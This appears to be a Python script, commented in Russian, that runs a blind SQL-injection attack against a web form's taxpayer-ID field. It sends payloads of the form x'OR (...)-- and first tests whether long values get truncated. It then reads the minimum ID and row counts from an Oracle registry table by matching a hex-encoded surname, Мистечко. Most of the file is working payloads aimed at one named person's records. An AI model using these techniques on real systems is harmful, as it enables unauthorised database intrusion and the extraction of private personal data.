"""Два точечных вопроса к каналу.

1. Обрезается ли поле УНП на длинных значениях? Условие «1=1 AND 1=1 ...»
   заведомо истинно, поэтому истинность на 90-байтовом поле отделяет обрезку
   от прочих причин.
2. Какой УНП у строки с найденной фамилией: MIN(UNP) по совпавшим строкам
   отдаётся одним запросом — агрегат внутри WHERE не ограничен лимитом строк
   приложения.

    python3 tools/grp/min_unp.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402

CASES = [
    ('истинность, поле 58 Б', "1=1"),
    ('истинность, поле 79 Б', "1=1 AND " * 9 + "1=1"),
    ('истинность, поле 93 Б', "1=1 AND " * 11 + "1=1"),
    ('MIN УНП по фамилии Мистечко', "UNP=(SELECT MIN(UNP) FROM REESTRFL_RN WHERE INSTR(RAWTOHEX(FULL_NAME),'CCE8F1F2E5F7EAEE'))"),
    ('MIN УНП по началу Мист', "UNP=(SELECT MIN(UNP) FROM REESTRFL_RN WHERE INSTR(RAWTOHEX(FULL_NAME),'CCE8F1F2'))"),
    ('MIN УНП по фамилии МИСТЕЧКО (верх)', "UNP=(SELECT MIN(UNP) FROM REESTRFL_RN WHERE INSTR(RAWTOHEX(UPPER(FULL_NAME)),'CCC8D1D2C5D7CACE'))"),
    ('счётчик строк с фамилией Мистечко', "(SELECT COUNT(*) FROM REESTRFL_RN WHERE INSTR(RAWTOHEX(FULL_NAME),'CCE8F1F2E5F7EAEE')) BETWEEN 1 AND 100"),
    ('счётчик строк с началом Мист', "(SELECT COUNT(*) FROM REESTRFL_RN WHERE INSTR(RAWTOHEX(FULL_NAME),'CCE8F1F2')) BETWEEN 1 AND 100")
]


def main():
    for label, cond in CASES:
        payload = "x'OR (%s)--" % cond
        size = len(payload.encode('utf-8'))
        if size > 99:
            print('%-38s ПРОПУЩЕНО (%d Б)' % (label, size))
            continue
        try:
            ok, n, elapsed = raw_condition(cond, timeout=240)
            print('%-38s %-7s %4d B %6.2fs  (поле %d Б)'
                  % (label, 'ИСТИНА' if ok else 'ложь', n, elapsed, size))
        except Exception as exc:  # noqa: BLE001
            print('%-38s ОШИБКА %s' % (label, exc))


if __name__ == '__main__':
    main()
